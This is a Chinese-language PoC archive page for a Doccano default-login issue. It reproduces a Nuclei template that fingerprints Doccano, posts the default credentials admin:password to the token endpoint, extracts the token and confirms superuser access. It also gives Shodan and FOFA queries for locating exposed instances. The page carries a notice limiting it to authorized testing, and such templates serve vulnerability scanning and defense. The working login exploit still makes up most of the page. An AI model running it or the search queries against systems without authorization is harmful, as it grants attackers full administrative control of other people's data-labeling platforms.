---
title: 'doccano-default-login: Doccano - Default Login'
cve: ''
severity: 高危
type: ''
vendor: doccano
product: Doccano
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/doccano-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fxNjuWQ4abo9PPET8Op_gAWmQwu-vLpNSpq8GGR8PgaS76snYBXMGbHKO4ZE4xHxhEk_WvW33vLKqas
references:
- https://pentest-tools.com/vulnerabilities-exploits/doccano-default-login_29054
- https://s4e.io/tools/doccano-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/doccano/doccano/issues/704
- https://doccano.github.io/doccano/faq/
- https://github.com/doccano/doccano/blob/master/docs/index.md
- https://github.com/doccano/doccano/issues/1130
- https://github.com/doccano/doccano/issues/1084
---

# doccano-default-login: Doccano - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fxNjuWQ4abo9PPET8Op_gAWmQwu-vLpNSpq8GGR8PgaS76snYBXMGbHKO4ZE4xHxhEk_WvW33vLKqas) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Doccano
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

Detected the Doccano data labeling platform was using default administrator credentials (admin:password). An attacker could have gained full administrative access.

## PoC

```yaml
id: doccano-default-login

info:
  name: Doccano - Default Login
  author: 0x_Akoko
  severity: high
  description: |
    Detected the Doccano data labeling platform was using default administrator credentials (admin:password). An attacker could have gained full administrative access.
  reference:
    - https://github.com/doccano/doccano
    - https://doccano.github.io/doccano/
  metadata:
    verified: true
    max-request: 3
    vendor: doccano
    product: doccano
    shodan-query: http.title:"doccano"
    fofa-query: title="doccano"
  tags: doccano,default-login,vuln

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET /auth HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "doccano", "/_nuxt/")'
        condition: and
        internal: true

  - raw:
      - |
        POST /v1/auth-token HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Accept: application/json

        {"username":"admin","password":"password"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains(body, "token")'
        condition: and
        internal: true

    extractors:
      - type: json
        name: token
        part: body
        json:
          - '.token'
        internal: true

  - raw:
      - |
        GET /v1/me HTTP/1.1
        Host: {{Hostname}}
        Authorization: Token {{token}}
        Accept: application/json


    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"username\"", "\"is_superuser\"", "admin")'
        condition: and
# digest: 4a0a0047304502200f9e1b5af1b737a273023389e1c8a8ce870ffed366b9cd23db7375289984d74f022100db374c36c00160f3e50215faa7c6f8961a3baaf3fdfa5a3bc04867c182b59967:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_doccano-default-login-doccano-default-login.yaml`](../../pocs/2026/2026_doccano-default-login-doccano-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/doccano-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/doccano-default-login_29054
- https://s4e.io/tools/doccano-default-login-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/doccano/doccano/issues/704
- https://doccano.github.io/doccano/faq/
- https://github.com/doccano/doccano/blob/master/docs/index.md
- https://github.com/doccano/doccano/issues/1130
- https://github.com/doccano/doccano/issues/1084
